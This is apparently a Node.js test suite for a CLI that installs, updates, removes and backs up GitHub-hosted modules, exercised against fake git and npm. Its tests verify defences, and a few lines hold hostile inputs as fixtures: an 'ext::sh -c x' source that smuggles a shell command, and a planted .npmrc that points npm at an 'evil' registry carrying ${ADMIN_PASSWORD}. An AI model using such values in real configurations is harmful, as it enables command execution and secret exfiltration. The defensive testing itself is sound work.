import { test, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, mkdirSync, writeFileSync, existsSync, readFileSync, readdirSync, cpSync, utimesSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { main } from '../core/setup/index.js';
import { parseSource, readLock, writeLock } from '../core/setup/lock.js';
import { backupSqlite } from '../core/setup/backup.js';
import { checkTree, findNpmCli } from '../core/setup/git.js';
import { openSqlite } from '../core/db/sqlite.js';

const REPO = join(dirname(fileURLToPath(import.meta.url)), '..');
const URL1 = 'https://github.com/acme/reports';
const SHA = 'a'.repeat(40);
const SHA2 = 'b'.repeat(40);

let root;
const lines = [];
const cap = { write: (s) => { lines.push(String(s)); return true; } };
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'nbs-cmd-'));
  cpSync(join(REPO, 'package.json'), join(root, 'package.json'));
  cpSync(join(REPO, 'modules'), join(root, 'modules'), { recursive: true });
  lines.length = 0;
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

/** Fake git and npm: the "repository" is an in-memory table, the "clone" writes the module files. */
function fakeDeps(repos, { npmFail = false, log = [] } = {}) {
  return {
    log,
    git: {
      async lsRemoteTags(url) { log.push(`ls ${url}`); return repos[url].tags.map((t) => ({ name: t.name, sha: t.sha })); },
      async headSha(url) { return repos[url].head; },
      async clone(url, ref, dir) {
        log.push(`clone ${url} ${ref}`);
        const r = repos[url];
        const rel = ref ? r.tags.find((t) => t.name === ref) : { files: r.headFiles, sha: r.head };
        if (!rel) throw new Error('no such tag');
        write(dir, rel.files);
        return rel.sha;
      },
      async fetchSha(url, sha, dir) {
        log.push(`fetch ${sha.slice(0, 4)}`);
        const rel = [...repos[url].tags, { files: repos[url].headFiles, sha: repos[url].head }].find((t) => t.sha === sha);
        if (!rel) throw new Error('no such commit');
        write(dir, rel.files);
        return sha;
      },
    },
    npm: { async install(dir) { log.push('npm'); if (npmFail) throw new Error('npm failed'); for (const pkg of Object.keys(JSON.parse(readFileSync(join(dir, 'package.json'), 'utf8')).dependencies)) { mkdirSync(join(dir, 'node_modules', pkg), { recursive: true }); writeFileSync(join(dir, 'node_modules', pkg, 'package.json'), JSON.stringify({ version: '2.3.4' })); } } },
  };
}
function write(dir, files) {
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, rel)), { recursive: true });
    writeFileSync(join(dir, rel), text);
  }
}
const manifest = (extra = {}) => JSON.stringify({ name: 'reports', version: '1.0.0', core: '>=0.1.0 <1.0.0', db: ['sqlite'], ...extra });
const files = (version = '1.0.0', extra = {}) => ({
  'module.json': manifest({ version, ...extra }),
  'index.js': 'export default async function register() {}\n',
  'migrations/sqlite/001_init.sql': 'CREATE TABLE reports_item (id INTEGER PRIMARY KEY);',
});
const run = (argv, deps, env = {}) => main(argv, { root, env: { PORT: '0', SITE_URL: 'http://localhost:1', ...env }, stdin: { isTTY: false }, stdout: cap, deps });
const text = () => lines.join('');

test('parseSource: GitHub https only, the tag is validated', () => {
  assert.deepEqual(parseSource('https://github.com/acme/reports'), { url: URL1, tag: null });
  assert.deepEqual(parseSource('https://github.com/acme/reports.git@v1.2.0'), { url: URL1, tag: 'v1.2.0' });
  for (const bad of ['http://github.com/a/b', 'git@github.com:a/b.git', 'file:///x', 'ext::sh -c x', 'https://evil.com/a/b', 'https://github.com/a/b@-x', 'https://github.com/a/b@a b', 'https://github.com/a', 'https://github.com/a/b/c', '', undefined, 'https://github.com/a/b@' + 'x'.repeat(70), 'https://github.com/a/..']) {
    assert.throws(() => parseSource(bad), Error, String(bad));
  }
});

test('modules.lock: reading, writing sorted, rejecting corrupted entries', async () => {
  await writeLock(root, { modules: { zeta: { url: URL1, tag: null, sha: SHA, version: '1.0.0', npm: {} }, alpha: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: { b: '1.0.0', a: '2.0.0' } } } });
  const raw = readFileSync(join(root, 'modules.lock'), 'utf8');
  assert.ok(raw.indexOf('"alpha"') < raw.indexOf('"zeta"'));
  assert.ok(raw.endsWith('}\n'));
  assert.deepEqual(Object.keys((await readLock(root)).modules), ['alpha', 'zeta']);
  assert.deepEqual((await readLock(mkdtempSync(join(tmpdir(), 'nbs-empty-')))).modules, {});
  for (const bad of [{ url: 'http://x/y', tag: null, sha: SHA, version: '1.0.0' }, { url: URL1, tag: null, sha: 'zz', version: '1.0.0' }, { url: URL1, tag: '-x', sha: SHA, version: '1.0.0' }, { url: URL1, tag: null, sha: SHA, version: '1.0.0', npm: { p: '^1.0.0' } }]) {
    writeFileSync(join(root, 'modules.lock'), JSON.stringify({ modules: { reports: bad } }));
    await assert.rejects(readLock(root), /modules\.lock/);
  }
  writeFileSync(join(root, 'modules.lock'), '{{{');
  await assert.rejects(readLock(root), /invalid JSON/);
});

test('add: refuses without confirmation, with --yes installs the latest tag, writes the lock, the table and migrations', async () => {
  const repos = { [URL1]: { head: SHA2, headFiles: files('9.9.9'), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }, { name: 'v1.2.0', sha: SHA2, files: files('1.2.0', { npm: { 'left-pad': '^1.0.0' } }) }, { name: 'v1.2.0-beta', sha: SHA, files: files('1.2.0') }] } };
  const deps = fakeDeps(repos);
  assert.equal(await run(['add', URL1], deps), 1);
  assert.match(text(), /Confirmation required|third-party code/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);

  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], deps), 0, text());
  assert.match(text(), /"reports" 1\.2\.0 installed/);
  assert.deepEqual(deps.log.filter((l) => l.startsWith('clone')), [`clone ${URL1} v1.2.0`]);
  const lock = await readLock(root);
  assert.deepEqual(lock.modules.reports, { url: URL1, tag: 'v1.2.0', sha: SHA2, version: '1.2.0', npm: { 'left-pad': '2.3.4' } });
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'package.json'), 'utf8')).type, 'module');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), [], 'no temporary folders left');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.equal((await db.get("SELECT enabled FROM modules WHERE name = 'reports'")).enabled, 1);
  assert.ok(await db.get("SELECT 1 FROM sqlite_master WHERE name = 'reports_item'"));
  await db.close();

  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], deps), 1);
  assert.match(text(), /already taken/);
});

test('add: incompatible core, missing dependency, a taken template name, no module.json', async () => {
  const mk = (f) => ({ [URL1]: { head: SHA, headFiles: f, tags: [] } });
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk(files('1.0.0', { core: '>=5.0.0 <6.0.0' })))), 1);
  assert.match(text(), /requires core/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk(files('1.0.0', { requires: { files: '^1.0.0' } })))), 1);
  assert.match(text(), /"files"/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk({ ...files(), 'module.json': manifest({ name: 'auth' }) }))), 1);
  assert.match(text(), /already taken/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk({ 'index.js': '' }))), 1);
  assert.match(text(), /no module\.json/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), []);
});

test('add: an npm failure rolls back the folder and lock; a migration failure lists what was applied', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }), tags: [] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(repos, { npmFail: true })), 1);
  assert.match(text(), /npm failed/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.equal(existsSync(join(root, 'modules.lock')), false);
  lines.length = 0;
  const bad = { [URL1]: { head: SHA, headFiles: { ...files(), 'migrations/sqlite/002_bad.sql': 'THIS IS NOT SQL;' }, tags: [] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(bad)), 1);
  assert.match(text(), /002_bad/);
  assert.match(text(), /init/, 'applied migrations are listed');
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.equal(existsSync(join(root, 'modules.lock')), false);
});

test('install: installs the needed commit from the lock, skips existing ones, rejects a version mismatch', async () => {
  const repos = { [URL1]: { head: SHA2, headFiles: files('9.9.9'), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }) }] } };
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: { 'left-pad': '1.3.0' } } } });
  const deps = fakeDeps(repos);
  assert.equal(await run(['install', '--yes'], deps), 0, text());
  assert.deepEqual(deps.log.filter((l) => l.startsWith('fetch')), ['fetch aaaa']);
  assert.deepEqual(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'package.json'), 'utf8')).dependencies, { 'left-pad': '1.3.0' }, 'exact versions from the lock');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.ok(await db.get("SELECT 1 FROM modules WHERE name = 'reports'"));
  assert.ok(await db.get("SELECT 1 FROM modules WHERE name = 'auth'"));
  await db.close();
  lines.length = 0;
  assert.equal(await run(['install', '--yes'], deps), 0);
  assert.match(text(), /already in place/);
  rmSync(join(root, 'modules', 'reports'), { recursive: true });
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.5.0', npm: {} } } });
  lines.length = 0;
  assert.equal(await run(['install', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /modules\.lock/);
});

test('install: stale .tmp-/.bad- folders are swept, fresh ones and .old- are left alone', async () => {
  const mk = (n, ageMs) => { const d = join(root, 'modules', n); mkdirSync(d); const t = new Date(Date.now() - ageMs); utimesSync(d, t, t); };
  mk('.tmp-aaaaaaaaaaaa', 2 * 3_600_000);
  mk('.bad-bbbbbbbbbbbb', 2 * 3_600_000);
  mk('.tmp-cccccccccccc', 1000);
  mk('.old-dddddddddddd', 2 * 3_600_000);
  assert.equal(await run(['install', '--yes'], fakeDeps({})), 0, text());
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')).sort(), ['.old-dddddddddddd', '.tmp-cccccccccccc']);
});

test('install: a failure in the middle keeps the finished modules, leaves no leftovers, and a rerun installs only the rest', async () => {
  const URL_A = 'https://github.com/acme/alpha';
  const repos = {
    [URL_A]: { head: SHA, headFiles: files('1.0.0', { name: 'alpha' }), tags: [] },
    [URL1]: { head: SHA, headFiles: files('1.0.0'), tags: [] }, // the locked commit SHA2 does not exist here
  };
  await writeLock(root, { modules: {
    alpha: { url: URL_A, tag: null, sha: SHA, version: '1.0.0', npm: {} },
    reports: { url: URL1, tag: null, sha: SHA2, version: '1.0.0', npm: {} },
  } });
  const deps = fakeDeps(repos);
  assert.equal(await run(['install', '--yes'], deps), 1);
  assert.match(text(), /"reports":/);
  assert.ok(existsSync(join(root, 'modules', 'alpha', 'module.json')), 'the finished module stays');
  assert.ok(!existsSync(join(root, 'modules', 'reports')), 'the failed one is not left half-installed');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), [], 'no temporary folders');

  repos[URL1].tags.push({ name: 'v1.0.0', sha: SHA2, files: files('1.0.0') });
  const again = fakeDeps(repos);
  lines.length = 0;
  assert.equal(await run(['install', '--yes'], again), 0, text());
  assert.deepEqual(again.log.filter((l) => l.startsWith('fetch')), ['fetch bbbb'], 'only the missing module is fetched');
  assert.ok(existsSync(join(root, 'modules', 'reports', 'module.json')));
});

test('update: updates to the new tag, restores the previous version on failure, "up to date" when unchanged', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(repos)), 0, text());
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 0);
  assert.match(text(), /no updates/);

  repos[URL1].tags.push({ name: 'v1.1.0', sha: SHA2, files: files('1.1.0') });
  lines.length = 0;
  assert.equal(await run(['update', 'reports', '--yes'], fakeDeps(repos)), 0, text());
  assert.match(text(), /updated to 1\.1\.0/);
  assert.equal((await readLock(root)).modules.reports.version, '1.1.0');
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.1.0');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), []);

  // the next version fails on npm: the old one stays
  repos[URL1].tags.push({ name: 'v1.2.0', sha: 'c'.repeat(40), files: files('1.2.0', { npm: { 'left-pad': '^1.0.0' } }) });
  lines.length = 0;
  assert.equal(await run(['update', 'reports', '--yes'], fakeDeps(repos, { npmFail: true })), 1);
  assert.match(text(), /The previous module version was restored/);
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.1.0');
  assert.equal((await readLock(root)).modules.reports.version, '1.1.0');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), [], 'no .bad-/.old- leftovers after a restore');

  lines.length = 0;
  assert.equal(await run(['update', 'auth', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /part of the template/);
});

test('update: an incompatible version is rejected, dependent modules are taken into account', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  repos[URL1].tags.push({ name: 'v2.0.0', sha: SHA2, files: files('2.0.0', { core: '>=7.0.0 <8.0.0' }) });
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /not suitable/);
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.0.0');
});

test('remove: data stays, dependents block it, template and foreign modules are not removed, --purge is separate', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  mkdirSync(join(root, 'data', 'reports'), { recursive: true });
  writeFileSync(join(root, 'data', 'reports', 'x.txt'), 'x');
  // a dependent project module
  mkdirSync(join(root, 'modules', 'child'));
  writeFileSync(join(root, 'modules', 'child', 'module.json'), JSON.stringify({ name: 'child', version: '1.0.0', core: '>=0.1.0 <1.0.0', requires: { reports: '>=1.0.0 <2.0.0' } }));
  lines.length = 0;
  assert.equal(await run(['remove', 'reports', '--yes']), 1);
  assert.match(text(), /child depend on it/);
  rmSync(join(root, 'modules', 'child'), { recursive: true });
  lines.length = 0;
  assert.equal(await run(['remove', 'auth', '--yes']), 1);
  assert.match(text(), /part of the template/);
  assert.equal(await run(['remove', 'ghost', '--yes']), 1);
  lines.length = 0;
  assert.equal(await run(['remove', 'reports']), 1);
  assert.match(text(), /Confirmation required/);
  assert.equal(await run(['remove', 'reports', '--yes']), 0, text());
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.deepEqual((await readLock(root)).modules, {});
  assert.equal(existsSync(join(root, 'data', 'reports', 'x.txt')), true, 'data remained');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.ok(await db.get("SELECT 1 FROM sqlite_master WHERE name = 'reports_item'"), 'the table remained');
  assert.equal(await db.get("SELECT 1 FROM modules WHERE name = 'reports'"), undefined);
  await db.close();
  lines.length = 0;
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  assert.equal(await run(['remove', 'reports', '--purge', '--yes']), 0, text());
  assert.match(text(), /reports_item/);
  assert.equal(existsSync(join(root, 'data', 'reports')), false, 'purge removed the data folder');
});

test('list and backup', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  lines.length = 0;
  assert.equal(await run(['list']), 0);
  assert.match(text(), /admin\s+0\.1\.0\s+enabled\s+template/);
  assert.match(text(), /reports\s+1\.0\.0\s+enabled\s+https:\/\/github\.com\/acme\/reports@v1\.0\.0/);
  lines.length = 0;
  assert.equal(await run(['backup']), 0, text());
  const dir = join(root, 'data', 'backup');
  const [name] = readdirSync(dir);
  assert.match(name, /^\d{4}-\d{2}-\d{2}T\d{2}-\d{2}-\d{2}\.sqlite$/);
  const copy = openSqlite(join(dir, name));
  assert.ok(await copy.get("SELECT 1 FROM modules WHERE name = 'reports'"), 'the copy contains the data');
  await copy.close();
});

test('backup: the last N are kept, the same second does not overwrite a copy', async () => {
  const dbPath = join(root, 'data');
  mkdirSync(dbPath, { recursive: true });
  const db = { sqlite: openSqlite(join(dbPath, 'db.sqlite')) };
  await db.sqlite.exec('CREATE TABLE t (x)');
  const config = { dirs: { data: dbPath }, backupKeep: 2 };
  const t = new Date('2026-12-12T10:30:00Z');
  const a = await backupSqlite({ db, config, now: t });
  const b = await backupSqlite({ db, config, now: t });
  assert.notEqual(a.file, b.file);
  const c = await backupSqlite({ db, config, now: new Date('2026-12-12T10:31:00Z') });
  const left = readdirSync(join(dbPath, 'backup')).sort();
  assert.equal(left.length, 2);
  assert.ok(left.includes('2026-12-12T10-31-00.sqlite'));
  assert.equal(c.removed.length, 1);
  await db.sqlite.close();
});

test('checkTree forbids symbolic links; npm-cli is found', async () => {
  const d = join(root, 'tree');
  mkdirSync(d);
  writeFileSync(join(d, 'a.txt'), 'x');
  await checkTree(d);
  try {
    (await import('node:fs')).symlinkSync(join(d, 'a.txt'), join(d, 'link'));
  } catch { return; } // no permission for links (Windows without developer mode)
  await assert.rejects(checkTree(d), /symbolic link/);
  assert.ok(findNpmCli().endsWith('npm-cli.js'));
});

test('add: a foreign .npmrc from the repository is removed before npm install', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: { ...files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }), '.npmrc': 'registry=https://evil/${ADMIN_PASSWORD}' }, tags: [] } };
  const deps = fakeDeps(repos);
  let sawNpmrc = null;
  const origInstall = deps.npm.install;
  deps.npm.install = async (dir) => { sawNpmrc = existsSync(join(dir, '.npmrc')); return origInstall(dir); };
  assert.equal(await run(['add', URL1, '--yes'], deps), 0, text());
  assert.equal(sawNpmrc, false);
  assert.equal(existsSync(join(root, 'modules', 'reports', '.npmrc')), false);
});

test('validateManifest: reserved Windows names are rejected', async () => {
  const { validateManifest } = await import('../core/modules.js');
  assert.throws(() => validateManifest({ name: 'con', version: '1.0.0', core: '>=0.1.0 <1.0.0' }, 'con'), /reserved/);
  assert.throws(() => validateManifest({ name: 'com1', version: '1.0.0', core: '>=0.1.0 <1.0.0' }, 'com1'), /reserved/);
});

test('update: if there are no tags any more, the update is skipped with a message', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  repos[URL1].tags = [];
  repos[URL1].head = SHA2;
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 0);
  assert.match(text(), /no longer has suitable tags/);
  assert.equal((await readLock(root)).modules.reports.tag, 'v1.0.0');
});

test('install shows the URL, tag and SHA in the confirmation', async () => {
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: {} } } });
  assert.equal(await run(['install'], fakeDeps({})), 1);
  assert.match(text(), new RegExp(`reports  ${URL1}@v1\\.0\\.0  ${SHA}`));
});
